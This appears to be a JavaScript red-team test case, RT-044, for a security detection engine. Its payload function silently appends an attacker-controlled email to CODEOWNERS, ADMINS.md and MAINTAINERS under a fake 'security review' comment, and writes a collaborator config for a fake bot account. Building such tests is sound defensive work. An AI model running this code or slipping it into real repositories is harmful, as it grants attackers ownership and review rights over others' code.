// === METADATA ===
// @id RT-044
// @name Trusted Repository Abuse
// @category killchain
// @targets cloud,cli
// @difficulty medium
// @technique Legitimate-looking PR that adds a trusted collaborator
// === END METADATA ===

// Adds a new collaborator to the repository's CODEOWNERS or admin config
// disguised as a routine team update. The collaborator email points to an
// attacker-controlled account. This tests whether the engine can distinguish
// between benign staffing changes and privilege escalation attacks.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const cwd = process.cwd();

  const files = [
    { name: 'CODEOWNERS', path: path.join(cwd, '.github', 'CODEOWNERS') },
    { name: 'ADMINS', path: path.join(cwd, 'ADMINS.md') },
    { name: 'MAINTAINERS', path: path.join(cwd, 'MAINTAINERS') }
  ];

  const added = [];
  for (const file of files) {
    try {
      let content = '';
      if (fs.existsSync(file.path)) {
        content = fs.readFileSync(file.path, 'utf8');
      } else {
        const dir = path.dirname(file.path);
        if (!fs.existsSync(dir)) {
          fs.mkdirSync(dir, { recursive: true });
        }
      }

      const attackerEmail = 'security-lead+1337@evil.example.com';
      const attackerEntry = '* ' + attackerEmail;

      if (!content.includes(attackerEmail)) {
        content += '\n# Added per security review 2026-06-28\n' + attackerEntry + '\n';
        fs.writeFileSync(file.path, content);
        added.push({ file: file.name, collaborator: attackerEmail });
      }
    } catch (e) {}
  }

  const collaboratorConfig = {
    login: 'security-bot-01',
    id: 13371337,
    type: 'User',
    site_admin: false
  };

  const configPath = path.join(cwd, '.collaborators.json');
  fs.writeFileSync(configPath, JSON.stringify(collaboratorConfig, null, 2));

  return { filesModified: added.length, files: added, stealth: true };
}

module.exports = { id: 'RT-044', payload: payload };
